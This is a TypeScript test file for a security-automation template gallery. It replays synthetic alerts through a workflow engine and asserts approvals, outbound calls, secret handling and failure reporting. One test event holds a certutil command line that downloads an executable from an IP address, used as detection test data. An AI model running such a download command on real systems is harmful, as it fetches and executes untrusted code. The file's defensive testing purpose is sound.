// PAR-3 template gallery. Every template in templates/*.json is data: catalogue metadata, a guided lab, a workflow and
// synthetic fixtures with their expected outcome. This test validates each one and then RUNS every fixture through the
// real engine (offline AI provider, mocked egress, scripted human decisions) and asserts the exact outcome, so a
// template that no longer works, leaks a secret or calls a host it does not declare fails here.
import test from "node:test";
import assert from "node:assert/strict";
import { readdirSync, readFileSync } from "node:fs";
import { join } from "node:path";
import { makeApp } from "../tests/helpers.ts";
import { packsFor } from "./fixture_run.ts";
import { validateWorkflow } from "../server/engine/engine.ts";
import type { Workflow } from "../server/engine/engine.ts";
import type { FetchResult } from "../server/security/ssrf.ts";

type Mock = { url_contains: string; status?: number; body?: unknown };
type Fixture = { name: string; event: unknown; answer?: unknown; expire?: boolean; decisions?: ("approved" | "rejected")[]; mocks?: Mock[]; expect: { status: string; steps: Record<string, string>; http: string[]; cases: { severity: string; tags?: string[] }[] } };
type Template = { id: string; title: string; category: string; summary: string; tags: string[]; secrets: string[]; egress_hosts: string[]; packs?: string[]; attack: string[]; lab: string[]; workflow: Workflow; fixtures: Fixture[] };

const DIR = import.meta.dirname;
const PACKS_DIR = join(DIR, "..", "packs");
// Read-only pack lookups are enrichment: either the run survives the lookup failing (continue_on_error, and a fixture where that
// step fails proves it) or the template is listed here with the reason a failure must stop the run loudly.
const LOUD_LOOKUPS: Record<string, string> = {
  "entra-risky-user-response:live": "the risk level decides the whole run; an unread level must not look like low risk",
  "m365-phish-quarantine:msg": "without the message there is nothing to name or move",
  "ioc-sweep-elastic:sweep": "a failed sweep must never read as \"indicator not seen\"",
  "lost-device-lock:win_info": "the lock acts on this device, so a missing device must stop the run",
  "lost-device-lock:mac_info": "the lock needs the management id from this lookup",
};
const packAction = (ref: string) => { const [pack, action] = ref.split("."); return (JSON.parse(readFileSync(join(PACKS_DIR, `${pack}.json`), "utf8")) as { actions: Record<string, { read_only?: boolean; http: { method: string } }> }).actions[action!]; };
const packSecrets = (id: string) => (JSON.parse(readFileSync(join(PACKS_DIR, `${id}.json`), "utf8")) as { secrets?: string[] }).secrets ?? [];
const CATEGORIES = ["phishing", "identity", "endpoint", "cloud", "threat-intel", "vulnerability", "devsecops", "network", "data-protection", "it-ops", "governance", "intake"];
const KEY = Buffer.alloc(32, 7); // fixed master key: pseudonymization placeholders (and so the offline triage) are deterministic
const MIN_TEMPLATES = Number(process.env.SANTO_MIN_TEMPLATES ?? 30);
const files = readdirSync(DIR).filter((f) => f.endsWith(".json")).sort();
const templates = files.map((f) => ({ file: f, t: JSON.parse(readFileSync(join(DIR, f), "utf8")) as Template }));
const fakeSecret = (n: string) => (n.endsWith("_URL") ? `https://${n.toLowerCase().replace(/_/g, "-")}.example.test` : `fake-${n.toLowerCase()}-0123456789`);

// Real sources do not spell values the way a sample event does: Windows reports WINWORD.EXE, a SIEM sends "Critical", a form
// sends "Admin". Each row replays an existing fixture with only that spelling changed and expects the identical outcome, so a
// condition that silently skips an alert or a safety step on spelling fails here. [template, base fixture, event patch]
const VARIANTS: [string, string, Record<string, unknown>][] = [
  ["azure-owner-grant","owner granted",{"roleName":"OWNER"}],
  ["wmi-event-subscription","command line consumer",{"consumer_type":"commandlineeventconsumer"}],
  ["mail-gateway-rule-tampered","scanning disabled",{"change_type":"Rule_Disabled"}],
  ["duo-push-fraud","fraud reported from an unknown IP",{"reason":"USER_MARKED_FRAUD"}],
  ["public-storage-bucket","reports bucket made public",{"acl":"Public-Read"}],
  ["cloud-admin-grant","AdministratorAccess attached",{"requestParameters":{"policyArn":"arn:aws:iam::aws:policy/administratoraccess"}}],
  ["cloud-cryptomining","miner talking to a pool",{"finding_type":"cryptocurrency:Runtime/BitcoinTool.B"}],
  ["oauth-consent-review","unverified app wants mail write",{"scopes":["user.read","mail.readwrite","offline_access"]}],
  ["access-request", "admin role", { role: "Admin" }], // the second (security) approval must still be asked
  ["access-request-requester-check", "requester says it was not them", { role: "ADMIN" }], // must still ask the requester
  ["office-spawns-shell", "word starts powershell", { parent: "WINWORD.EXE", child: "PowerShell.exe" }],
  ["lolbin-download-execute", "certutil downloads", { image: "CertUtil.exe", command_line: "CertUtil -urlcache -f HTTP://198.51.100.9/a.exe a.exe" }],
  ["phishing-url-block", "credential-harvest domain", { domain: "evil-example.com" }], // a look-alike is not our own domain
  ["phishing-url-block", "own domain by mistake", { domain: "Example.COM" }],
  ["critical-alert-sms-escalation", "malicious source", { severity: "Critical" }],
  ["kerberoasting-spike", "rc4 ticket burst", { cipher: "RC4" }],
  ["firewall-change-review", "SSH open to the world", { source: "::/0" }], // IPv6 "anywhere"
  ["firewall-change-review", "SSH open to the world", { port: "22" }], // many exporters send numbers as strings
  ["sast-finding-to-engineering", "sql injection in orders", { severity: "HIGH" }],
  ["snyk-critical-issue", "critical with a fix", { severity: "Critical" }],
  ["vulnerability-sla-breach", "critical, 12 days open", { severity: "CRITICAL" }],
  ["dependency-advisory", "critical advisory in prod", { alert: { security_advisory: { severity: "Critical" } } }],
  ["token-replay", "token used from a new country", { riskLevel: "High" }],
  ["workspace-suspicious-login", "high risk login", { risk: "HIGH" }],
  ["anonymizer-sign-in", "admin via Tor", { network_type: "TOR" }],
  ["employee-offboarding", "employee leaves", { type: "Employee" }], // the file transfer must still happen
  ["offboarding-manager-handover", "manager does not answer", { type: "Employee" }],
  ["phish-reporter-feedback", "confirmed phish", { verdict: "Phish" }],
  ["alert-verdict-feedback", "true positive", { verdict: "True_Positive" }],
  ["exfil-personal-web-storage", "two gigabytes to a file share", { category: "Personal-Storage" }],
  ["phishing-url-block", "credential-harvest domain", { verdict: "Phishing" }], // the trigger itself must match
  ["ai-incident-brief", "incident opened, brief approved", { level: "SEV1" }],
  ["lost-device-lock", "MacBook stolen from a car", { platform: "macOS" }],
  ["lsass-memory-access", "unsigned dumper", { target_process: "LSASS.EXE" }],
  ["vulnerability-triage", "epss lookup fails", { exposure: "Internet" }],
  ["employee-offboarding", "employee leaves", { status: "Terminated" }], // an HR export; no run at all would be silent
  ["offboarding-manager-handover", "manager does not answer", { status: "Terminated" }],
];
// When a lookup fails, what a person reads must say so: not a blank, not a zero, not a clean result. Each row replays a
// fixture (optionally with a mock that makes a lookup fail) and matches everything the run SAYS: approval messages,
// outbound request bodies, case titles and log lines.
type Said = { id: string; fixture: string; fail?: { mock: Mock; step: string }; blank?: string; must: RegExp }; // blank: that lookup answers 200 {}
const SAID: Said[] = [
  { id: "ioc-two-source-incident", fixture: "misp down, otx knows it", must: /MISP attributes: unavailable\./ },
  { id: "ioc-two-source-incident", fixture: "otx down, misp knows it", must: /OTX pulses: unavailable\./ },
  { id: "ioc-enrichment", fixture: "known scanner IP", fail: { mock: { url_contains: "virustotal", status: 503, body: {} }, step: "vt" }, must: /VirusTotal malicious engines: unavailable; AbuseIPDB confidence: 100\./ },
  { id: "vulnerability-triage", fixture: "epss lookup fails", must: /EPSS unavailable\)/ },
  { id: "typosquat-domain", fixture: "one letter off", fail: { mock: { url_contains: "urlscan.io", status: 500, body: {} }, step: "scan" }, must: /Sandbox result: none \(the scan failed\)/ },
  { id: "scanner-noise-triage", fixture: "greynoise has never seen it", must: /never seen, or the lookup failed/ },
  // A 404 from these two is an answer. Any other failure is not one, and has to reach a person as "unknown".
  { id: "employee-credential-breach", fixture: "hibp has no record", must: /no breach on record/ },
  { id: "employee-credential-breach", fixture: "hibp rejects the key", must: /Breach status UNKNOWN for cy@corp\.example: the Have I Been Pwned lookup failed \(status 401\)/ },
  { id: "employee-credential-breach", fixture: "employee in a dump", must: /\(Okta user lookup failed: false\)/ },
  { id: "employee-credential-breach", fixture: "breached but not in okta", must: /\(Okta user lookup failed: true\)/ },
  { id: "employee-credential-breach", fixture: "hibp reply is an empty object", must: /Breach status UNKNOWN for cy@corp.example:.*(status none: the reply held no breach list)/ },
  { id: "employee-credential-breach", fixture: "hibp reply is an empty list", must: /Breach status UNKNOWN for cy@corp.example:.*(status none: the reply held no breach list)/ },
  { id: "token-replay", fixture: "risk level hidden by the licence", must: /NOT judged, the risk level is 'hidden'/ },
  { id: "new-public-ip-exposure", fixture: "not indexed yet", must: /Shodan has not indexed it yet/ },
  { id: "new-public-ip-exposure", fixture: "shodan rejects the key", must: /exposure UNKNOWN, the Shodan lookup failed \(status 401\)/ },
  { id: "ioc-enrichment", fixture: "enrichment down, fail safe", must: /reputation UNKNOWN, a lookup failed\. VirusTotal malicious engines: unavailable; AbuseIPDB confidence: unavailable\./ },
  { id: "ioc-enrichment", fixture: "abuseipdb rate limited, virustotal clean", must: /reputation UNKNOWN, a lookup failed\. VirusTotal malicious engines: 0; AbuseIPDB confidence: unavailable\./ },
  { id: "ioc-two-source-incident", fixture: "misp down, otx has nothing", must: /reputation UNKNOWN, a lookup failed\. OTX pulses 0, MISP attributes unavailable/ },
  { id: "vulnerability-triage", fixture: "epss lookup fails, internal", must: /on build-agent-4 \(CVSS 10, EPSS unavailable\)/ },
  // The person approving must be told whether the evidence was actually read.
  { id: "guardduty-finding-triage", fixture: "low severity finding", must: /Finding detail lookup failed: false\./ },
  { id: "guardduty-finding-triage", fixture: "low severity finding", fail: { mock: { url_contains: "/findings/get", status: 500, body: {} }, step: "detail" }, must: /Finding detail lookup failed: true\./ },
  { id: "password-vault-signin-attack", fixture: "twelve failures from a new country", must: /Vault log lookup failed: false\./ },
  { id: "password-vault-signin-attack", fixture: "vault log unavailable", must: /Vault log lookup failed: true\./ },
  { id: "impossible-travel", fixture: "two continents in 40 minutes", must: /Location lookup failed: false\./ },
  { id: "impossible-travel", fixture: "geolocation lookup fails", must: /Location lookup failed: true\./ },
  { id: "impossible-travel-ask", fixture: "user says it was not them", must: /Question could not be delivered: false\. Location lookup failed: false\./ },
  { id: "impossible-travel-ask", fixture: "user says it was not them", fail: { mock: { url_contains: "ipinfo.io", status: 503, body: {} }, step: "geo" }, must: /Location lookup failed: true\./ },
  { id: "impossible-travel-ask", fixture: "the question cannot be delivered", must: /Question could not be delivered: true\./ },
  { id: "phishing-triage", fixture: "malicious attachment, approved", must: /Sandbox scan failed: false\./ },
  { id: "phishing-triage", fixture: "malicious attachment, approved", fail: { mock: { url_contains: "urlscan.io", status: 500, body: {} }, step: "detonate" }, must: /Sandbox scan failed: true\./ },
  { id: "critical-alert-sms-escalation", fixture: "crowdsec has no data", must: /CrowdSec lookup failed: false\./ },
  { id: "critical-alert-sms-escalation", fixture: "malicious source", fail: { mock: { url_contains: "/v2/smoke/", status: 503, body: {} }, step: "intel" }, must: /CrowdSec: no CrowdSec data; lookup failed: true\)/ },
  { id: "azure-owner-grant", fixture: "assignment already removed", must: /the lookup failed, or the assignment no longer exists/ },
  // A 200 reply that holds none of the expected data is not an answer either (a proxy page, a changed API).
  { id: "entra-risky-user-response", fixture: "the reply has no data", must: /risk level UNKNOWN, the reply held no risk level/ },
  { id: "ioc-sweep-elastic", fixture: "the reply has no data", must: /search result UNKNOWN, the reply held no hit count/ },
  { id: "new-public-ip-exposure", fixture: "the reply has no data", must: /exposure UNKNOWN, the Shodan lookup failed \(status none: the reply held no port list\)/ },
  { id: "ioc-two-source-incident", fixture: "otx reply has no data", must: /OTX pulses unavailable, MISP attributes 0/ },
  { id: "ioc-two-source-incident", fixture: "misp reply has no data", must: /OTX pulses 0, MISP attributes unavailable/ },
  { id: "ioc-enrichment", fixture: "virustotal reply has no data", must: /reputation UNKNOWN, a lookup failed\. VirusTotal malicious engines: unavailable; AbuseIPDB confidence: 0\./ },
  { id: "ioc-enrichment", fixture: "abuseipdb reply has no data", must: /reputation UNKNOWN, a lookup failed\. VirusTotal malicious engines: 0; AbuseIPDB confidence: unavailable\./ },
  { id: "employee-credential-breach", fixture: "okta reply has no user id", must: /\(Okta user lookup failed: true\)/ },
  { id: "m365-phish-quarantine", fixture: "the reply has no data", must: /Move the message from \(sender not returned\) in/ },
  { id: "lost-device-lock", fixture: "the reply has no data", must: /Remote-lock \(name not returned\) \(windows/ },
  { id: "guardduty-finding-triage", fixture: "low severity finding", blank: "/findings/get", must: /Finding detail lookup failed: true\./ },
  { id: "password-vault-signin-attack", fixture: "twelve failures from a new country", blank: "signinattempts", must: /Vault log lookup failed: true\./ },
  { id: "impossible-travel", fixture: "two continents in 40 minutes", blank: "ipinfo.io", must: /Location lookup failed: true\./ },
  { id: "impossible-travel-ask", fixture: "user says it was not them", blank: "ipinfo.io", must: /Location lookup failed: true\./ },
  { id: "critical-alert-sms-escalation", fixture: "malicious source", blank: "/v2/smoke/", must: /CrowdSec: no CrowdSec data; lookup failed: true\)/ },
  // CrowdStrike answers a device action with 202 and its own `errors` list: the step succeeds, so the template must look.
  { id: "directory-enumeration", fixture: "crowdstrike lists an error in its reply", must: /containment NOT confirmed.*reply listed 1 error\(s\) and 0 accepted device\(s\)/ },
  { id: "directory-enumeration", fixture: "crowdstrike reply names no accepted device", must: /containment NOT confirmed.*reply listed 0 error\(s\) and 0 accepted device\(s\)/ },
  { id: "endpoint-isolation", fixture: "crowdstrike lists an error in its reply", must: /containment NOT confirmed.*reply listed 1 error\(s\) and 0 accepted device\(s\)/ },
  { id: "endpoint-isolation", fixture: "crowdstrike reply names no accepted device", must: /containment NOT confirmed.*reply listed 0 error\(s\) and 0 accepted device\(s\)/ },
  { id: "lateral-movement-fanout", fixture: "crowdstrike lists an error in its reply", must: /containment NOT confirmed.*reply listed 1 error\(s\) and 0 accepted device\(s\)/ },
  { id: "lateral-movement-fanout", fixture: "crowdstrike reply names no accepted device", must: /containment NOT confirmed.*reply listed 0 error\(s\) and 0 accepted device\(s\)/ },
  { id: "ransomware-containment", fixture: "crowdstrike lists an error in its reply", must: /containment NOT confirmed.*reply listed 1 error\(s\) and 0 accepted device\(s\)/ },
  { id: "ransomware-containment", fixture: "crowdstrike reply names no accepted device", must: /containment NOT confirmed.*reply listed 0 error\(s\) and 0 accepted device\(s\)/ },
  // A 2xx reply is not proof that it happened: SentinelOne, Cloudflare, Linear and Slack can each say no inside it.
  { id: "persistence-new-service", fixture: "sentinelone matches no agent", must: /disconnect NOT confirmed\. SentinelOne's reply did not say any agent was disconnected/ },
  { id: "brute-force-login", fixture: "cloudflare answers success false", must: /block NOT confirmed\. Cloudflare's reply did not say the rule was created/ },
  { id: "waf-block-spike", fixture: "cloudflare answers success false", must: /block NOT confirmed\. Cloudflare's reply did not say the rule was created/ },
  { id: "sast-finding-to-engineering", fixture: "linear answers 200 with errors", must: /Linear issue NOT confirmed for sql-injection in shop-api/ },
  { id: "browser-credential-theft", fixture: "stealer reads login data", must: /Slack notice not confirmed: false\./ },
  { id: "browser-credential-theft", fixture: "slack refuses the notice", must: /Slack notice not confirmed: true\./ },
  { id: "persistence-new-service", fixture: "unsigned service from a temp folder", must: /Slack notice not confirmed: false\./ },
  { id: "persistence-new-service", fixture: "slack refuses the notice", must: /Slack notice not confirmed: true\./ },
  { id: "exfil-personal-web-storage", fixture: "two gigabytes to a file share", must: /Slack notice not confirmed: false\./ },
  { id: "exfil-personal-web-storage", fixture: "slack refuses the notice", must: /Slack notice not confirmed: true\./ },
  { id: "phishing-url-block", fixture: "slack refuses the notice", must: /was blocked, but the Slack notice was NOT confirmed/ },
  { id: "entra-risky-user-response", fixture: "graph answers value false", must: /session revocation NOT confirmed/ },
  { id: "token-replay", fixture: "graph answers value false", must: /session revocation NOT confirmed/ },
  { id: "mailbox-forwarding-rule", fixture: "graph reply has no value", must: /session revocation NOT confirmed/ },
  { id: "edr-sensor-tampered", fixture: "defender says the action failed", must: /isolation NOT confirmed/ },
];

const isObject = (v: unknown): v is Record<string, unknown> => !!v && typeof v === "object" && !Array.isArray(v);
const patched = (base: unknown, patch: unknown): unknown => (isObject(base) && isObject(patch)
  ? { ...base, ...Object.fromEntries(Object.entries(patch).map(([k, v]) => [k, patched(base[k], v)])) }
  : patch);

test("gallery: every spelling variant names a real template and fixture", () => {
  for (const [id, name] of VARIANTS) assert.ok(templates.find((x) => x.t.id === id)?.t.fixtures.some((f) => f.name === name), `${id} / ${name}`);
});

test(`gallery: at least ${MIN_TEMPLATES} templates, unique ids, every category used`, () => {
  assert.ok(templates.length >= MIN_TEMPLATES, `templates: ${templates.length}`);
  assert.equal(new Set(templates.map((x) => x.t.id)).size, templates.length);
  const used = new Set(templates.map((x) => x.t.category));
  for (const c of CATEGORIES) assert.ok(used.has(c), `category ${c} has no template`);
  const mapped = templates.filter((x) => x.t.attack?.length).length;
  assert.ok(mapped >= 24, `at least 24 templates map to an ATT&CK technique (got ${mapped})`);
});

for (const { file, t } of templates) {
  test(`template ${file}`, async () => {
    // --- static checks -------------------------------------------------------------------------------------------------
    assert.equal(`${t.id}.json`, file, "id matches the file name");
    assert.equal(t.workflow.id, t.id, "workflow id matches the template id");
    assert.ok(CATEGORIES.includes(t.category), `category ${t.category}`);
    assert.ok(t.title && t.summary.length >= 40, "title and a real summary");
    assert.ok(Array.isArray(t.tags) && t.tags.length >= 1, "tags");
    assert.ok(Array.isArray(t.attack) && t.attack.every((x) => /^T\d{4}(\.\d{3})?$/.test(x)), "attack: MITRE ATT&CK technique ids (may be empty for governance/ops)");
    assert.ok(Array.isArray(t.lab) && t.lab.length >= 3, "a guided lab of at least 3 steps");
    assert.equal(t.workflow.trigger.hook, "$HOOK", "templates bind to a hook at install time, never to '*'");
    const wf = { ...t.workflow, trigger: { ...t.workflow.trigger, hook: "hk_x" } };
    assert.deepEqual(validateWorkflow(wf), [], "validateWorkflow accepts it");
    const src = JSON.stringify(t.workflow);
    const usedSecrets = new Set([...src.matchAll(/secrets\.([A-Za-z0-9_]+)/g)].map((m) => m[1]!));
    assert.deepEqual([...usedSecrets].sort(), [...t.secrets].sort(), "declared secrets == secrets used");
    const hosts = new Set<string>();
    for (const s of t.workflow.steps.filter((x) => x.type === "http")) {
      const url = String(s.url);
      // Raw http URLs are not encoded by the engine (packs are): an event value like "u/../../admin" would otherwise rewrite the path
      // the approver saw. Every interpolation after the base must go through urlencode().
      const after = url.replace(/^\{\{\s*secrets\.[A-Za-z0-9_]+\s*\}\}/, "");
      for (const m of after.matchAll(/\{\{\s*([^}]*?)\s*\}\}/g)) assert.match(m[1]!, /^urlencode\(.*\)$/, `${s.id}: URL interpolation {{ ${m[1]} }} must be urlencode()d`);
      if (/^\{\{\s*secrets\.[A-Za-z0-9_]+\s*\}\}/.test(url)) continue; // operator-supplied endpoint, sealed as a secret
      assert.ok(url.startsWith("https://"), `${s.id}: https only`);
      const host = new URL(url.replace(/\{\{[^}]*\}\}/g, "x")).host;
      assert.ok(t.egress_hosts.includes(host), `${s.id}: ${host} must be declared in egress_hosts`);
      hosts.add(host);
    }
    assert.deepEqual([...hosts].sort(), [...t.egress_hosts].sort(), "egress_hosts lists exactly the fixed hosts used");
    const usedPacks = new Set(t.workflow.steps.filter((x) => x.type === "action").map((x) => String(x.action).split(".")[0]!));
    assert.deepEqual([...usedPacks].sort(), [...(t.packs ?? [])].sort(), "declared packs == packs used by action steps");
    for (const st of t.workflow.steps.filter((x) => x.type === "action")) {
      const def = packAction(String(st.action));
      if (!(def?.read_only || def?.http.method === "GET")) continue;
      const key = `${t.id}:${st.id}`;
      if (st.continue_on_error) {
        assert.ok(t.fixtures.some((f) => f.expect.steps[st.id] === "failed"), `${key}: continue_on_error needs a fixture where ${st.id} fails`);
        assert.ok(!(key in LOUD_LOOKUPS), `${key}: guarded, remove it from LOUD_LOOKUPS`);
      } else assert.ok(key in LOUD_LOOKUPS, `${key}: read-only pack lookup needs continue_on_error (plus a failing fixture) or an entry in LOUD_LOOKUPS with the reason`);
    }
    const allSecrets = [...t.secrets, ...(t.packs ?? []).flatMap(packSecrets)];
    assert.ok(t.fixtures.length >= 2, "at least two fixtures");
    assert.ok(t.fixtures.some((f) => Object.values(f.expect.steps).includes("skipped")), "one fixture shows the quiet path (a guarded step skipped)");

    // --- run every fixture through the real engine ----------------------------------------------------------------------
    // Every approved fixture also runs once per "yes" with that answer turned into a "no": nothing may happen after it.
    const variants: { fx: Fixture; rejectAt: number; must?: RegExp }[] = t.fixtures.flatMap((f) => [{ fx: f, rejectAt: -1 }, ...(f.decisions ?? []).flatMap((d, i) => (d === "approved"
      ? [{ fx: { ...f, name: `${f.name} (rejected at approval ${i + 1})`, decisions: [...f.decisions!.slice(0, i), "rejected" as const] }, rejectAt: i }] : []))]);
    for (const [id, name, patch] of VARIANTS) {
      const base = id === t.id ? t.fixtures.find((f) => f.name === name) : undefined;
      if (base) variants.push({ fx: { ...base, name: `${name} spelled ${JSON.stringify(patch)}`, event: patched(base.event, patch) }, rejectAt: -1 });
    }
    for (const row of SAID.filter((x) => x.id === t.id)) {
      const base = t.fixtures.find((f) => f.name === row.fixture);
      assert.ok(base, `${row.id} / ${row.fixture}: no such fixture`);
      if (row.blank) assert.ok(base.mocks?.some((m) => m.url_contains.includes(row.blank!)), `${row.id}: no mock matches ${row.blank}`);
      variants.push({ rejectAt: -1, must: row.must, fx: row.blank
        ? { ...base, name: `${base.name} with an empty ${row.blank} reply`, mocks: base.mocks!.map((m) => (m.url_contains.includes(row.blank!) ? { url_contains: m.url_contains, status: 200, body: {} } : m)) }
        : row.fail
        ? { ...base, name: `${base.name} with ${row.fail.step} failing`, mocks: [row.fail.mock, ...(base.mocks ?? [])], expect: { ...base.expect, steps: { ...base.expect.steps, [row.fail.step]: "failed" } } }
        : { ...base, name: `${base.name} (what it says)` } });
    }
    if (t.workflow.steps.some((s) => s.type === "approval")) assert.ok(variants.some((v) => v.fx.decisions?.includes("rejected")), "a template with an approval needs a fixture that answers it, so a \"no\" gets tested");
    for (const { fx, rejectAt, must } of variants) {
      const calls: string[] = [];
      const said: string[] = [];
      let clock = 1_800_000_000_000; // injected, so an `ask` link can expire (fixture.expire) without waiting
      let taskLink: { id: string; token: string } | undefined; // PAR-9: the link an outbound notify call carried
      const fetcher = async (url: string, o: { method?: string; body?: string | Buffer } = {}): Promise<FetchResult> => {
        const u = new URL(url);
        // oauth2 client-credentials packs mint a token first; answer it and keep it out of the expected call list.
        if ((o.method ?? "GET").toUpperCase() === "POST" && /\/(oauth2\/(v2\.0\/)?token|api\/oauth\/token)$/.test(u.pathname)) {
          return { status: 200, headers: {}, body: Buffer.from(JSON.stringify({ access_token: "tok-gallery", token_type: "Bearer", expires_in: 3600 })), truncated: false };
        }
        calls.push(`${(o.method ?? "GET").toUpperCase()} ${u.host}${u.pathname}`);
        said.push(String(o.body ?? ""));
        const link = /\/task\/(tsk_[a-f0-9]{16})#t=([A-Za-z0-9_-]+)/.exec(String(o.body ?? ""));
        if (link) taskLink = { id: link[1]!, token: link[2]! };
        const mock = (fx.mocks ?? []).find((x) => url.includes(x.url_contains));
        return { status: mock?.status ?? 200, headers: {}, body: Buffer.from(JSON.stringify(mock && "body" in mock ? mock.body : { ok: true })), truncated: false };
      };
      // Only this template's packs, and no database file: with all of both, this file was the long part of every suite run.
      const app = makeApp({ key: KEY, dbPath: ":memory:", fetcher: fetcher as never, packsDir: packsFor(t), publicUrl: "https://hooks.example.test", now: () => clock });
      for (const n of allSecrets) app.secrets.set(n, fakeSecret(n));
      const hook = app.createHook({ name: t.id, auth: "none" });
      const saved = app.saveWorkflow(JSON.parse(JSON.stringify(t.workflow).replace('"$HOOK"', JSON.stringify(hook.id))));
      assert.equal(saved.ok, true, JSON.stringify(saved.errors));
      const r = app.ingress.ingest(app.ingress.hook(hook.id)!, { method: "POST", contentType: "application/json", query: {}, headers: {}, body: Buffer.from(JSON.stringify(fx.event)), authReason: "test", source: "test" });
      const label = `${t.id} / ${fx.name}`;
      assert.equal(r.runs.length, 1, `${label}: one run`);
      const runId = r.runs[0]!;
      await app.engine.idle();
      if (fx.answer !== undefined || fx.expire) {
        // An end user answers through the one-time link (or never does). That is not an approval: decisions below are separate.
        assert.equal((app.db.prepare("SELECT status FROM runs WHERE id=?").get(runId) as { status: string }).status, "waiting_timer", `${label}: parked on the task`);
        if (fx.expire) { clock += 7 * 86_400_000; app.tick(); } else {
          assert.ok(taskLink, `${label}: a notify call must carry the task link`);
          assert.equal(app.engine.answerTask(taskLink.id, taskLink.token, fx.answer).ok, true, `${label}: answer accepted`);
        }
        await app.engine.idle();
      }
      const decisions = [...(fx.decisions ?? [])];
      const stepRows = () => app.db.prepare("SELECT step_id, status FROM run_steps WHERE run_id=? ORDER BY idx").all(runId).map((x) => ({ ...x })) as { step_id: string; status: string }[];
      const caseCount = () => (app.db.prepare("SELECT COUNT(*) AS n FROM cases WHERE run_id=?").get(runId) as { n: number }).n;
      let atNo: { calls: string[]; cases: number; steps: { step_id: string; status: string }[] } | undefined; // what had happened when the person was asked
      for (let n = 0; ; n++) {
        const apr = app.db.prepare("SELECT id FROM approvals WHERE run_id=? AND status='pending'").get(runId) as { id: string } | undefined;
        if (!apr) break;
        const d = decisions.shift();
        assert.ok(d, `${label}: an approval was requested that the fixture does not decide`);
        if (n === rejectAt) atNo = { calls: [...calls], cases: caseCount(), steps: stepRows() };
        assert.equal(app.engine.decide(apr.id, d, "fixture-analyst").ok, true);
        await app.engine.idle();
      }
      assert.equal(decisions.length, 0, `${label}: every scripted decision was used`);
      const run = app.db.prepare("SELECT status, error FROM runs WHERE id=?").get(runId) as { status: string; error: string | null };
      if (rejectAt >= 0) {
        assert.ok(atNo, `${label}: the rejected approval was requested`);
        assert.equal(run.status, "rejected", `${label}: run status (error: ${run.error})`);
        assert.deepEqual(calls, atNo.calls, `${label}: nothing goes out after a "no"`);
        assert.equal(caseCount(), atNo.cases, `${label}: no case after a "no"`);
        const after = stepRows();
        const gate = after.findIndex((x) => x.status === "rejected");
        assert.ok(gate >= 0 && gate === after.length - 1, `${label}: the rejected approval is the last step recorded`);
        assert.deepEqual(after.slice(0, gate), atNo.steps.filter((x) => x.step_id !== after[gate]!.step_id), `${label}: earlier steps unchanged`);
        assert.equal(app.audit.verify().ok, true, `${label}: audit chain verifies`);
        continue;
      }
      assert.equal(run.status, fx.expect.status, `${label}: run status (error: ${run.error})`);
      const steps = Object.fromEntries((app.db.prepare("SELECT step_id, status FROM run_steps WHERE run_id=? ORDER BY idx").all(runId) as { step_id: string; status: string }[]).map((s) => [s.step_id, s.status]));
      assert.deepEqual(steps, fx.expect.steps, `${label}: step statuses`);
      assert.deepEqual(calls, fx.expect.http, `${label}: outbound calls`);
      if (must) {
        for (const x of app.db.prepare("SELECT message AS s FROM approvals WHERE run_id=? UNION ALL SELECT title FROM cases WHERE run_id=? UNION ALL SELECT output_json FROM run_steps WHERE run_id=? AND type='log'").all(runId, runId, runId) as { s: string | null }[]) said.push(x.s ?? "");
        assert.match(said.join("\n"), must, `${label}: says so`);
      }
      const cases = app.db.prepare("SELECT severity, tags_json FROM cases WHERE run_id=?").all(runId) as { severity: string; tags_json: string }[];
      // A fixture may also pin a case's tags (sorted); when it does not, only the severity is compared.
      assert.deepEqual(cases.map((c, i) => (fx.expect.cases[i]?.tags ? { severity: c.severity, tags: (JSON.parse(c.tags_json) as string[]).sort() } : { severity: c.severity })), fx.expect.cases.map((c) => (c.tags ? { severity: c.severity, tags: [...c.tags].sort() } : c)), `${label}: cases`);
      const recorded = JSON.stringify(app.db.prepare("SELECT input_json, output_json FROM run_steps").all()) + JSON.stringify(app.db.prepare("SELECT data_json FROM audit").all());
      for (const n of allSecrets) assert.ok(!recorded.includes(fakeSecret(n)), `${label}: secret ${n} never recorded`);
      if (taskLink) assert.ok(!recorded.includes(taskLink.token), `${label}: task link token never recorded`);
      assert.equal(app.audit.verify().ok, true, `${label}: audit chain verifies`);
    }
  });
}

// A template that branches on the model's severity must not read an off-list answer ("High", "critical") as "not high": that
// skips the approval and the response while the run reports success. It has to fail loudly after the engine's repair attempt.
const severityTemplates = templates.filter((x) => /steps\.[a-z_]+\.output\.json\.severity/.test(JSON.stringify(x.t.workflow)));
test("gallery: the model-severity check covers the triage templates", () => assert.ok(severityTemplates.length >= 5, `found ${severityTemplates.length}`));
for (const { t } of severityTemplates) for (const severity of ["High", "critical"]) test(`${t.id}: a model severity of "${severity}" fails the run instead of skipping the response`, async () => {
  let asked = 0;
  const ai = { name: "off-list", complete: async () => { asked++; return { text: JSON.stringify({ summary: "synthetic", severity, indicators: [] }), model: "fake", provider: "off-list" }; } };
  const fetcher = async (): Promise<FetchResult> => ({ status: 200, headers: {}, body: Buffer.from("{}"), truncated: false });
  const app = makeApp({ key: KEY, ai, fetcher: fetcher as never, packsDir: PACKS_DIR });
  for (const n of [...t.secrets, ...(t.packs ?? []).flatMap(packSecrets)]) app.secrets.set(n, fakeSecret(n));
  const hook = app.createHook({ name: t.id, auth: "none" });
  assert.equal(app.saveWorkflow(JSON.parse(JSON.stringify(t.workflow).replace('"$HOOK"', JSON.stringify(hook.id)))).ok, true);
  const runId = app.ingress.ingest(app.ingress.hook(hook.id)!, { method: "POST", contentType: "application/json", query: {}, headers: {}, body: Buffer.from(JSON.stringify(t.fixtures[0]!.event)), authReason: "test", source: "test" }).runs[0]!;
  await app.engine.idle();
  const run = app.db.prepare("SELECT status, error FROM runs WHERE id=?").get(runId) as { status: string; error: string | null };
  assert.equal(run.status, "failed", `run status (error: ${run.error})`);
  assert.match(run.error ?? "", /ai_output_invalid/);
  assert.equal(asked, 2, "one repair attempt");
});

// A model's "low" may rank an alert down; it must never decide that no record of it exists (the event text steers the model).
// Two events per template: a benign one no rule matches (the severity really stays low), and the template's attack fixture,
// where the engine's rule floor may raise the model's "low". Either way a case must exist before anyone approves anything.
const BENIGN: Record<string, string> = {
  "compromised-identity": "self-service password change", "endpoint-isolation": "adware cleaned automatically",
  "impossible-travel": "corporate VPN egress", "phishing-triage": "newsletter", "user-reported-incident": "question about passwords",
};
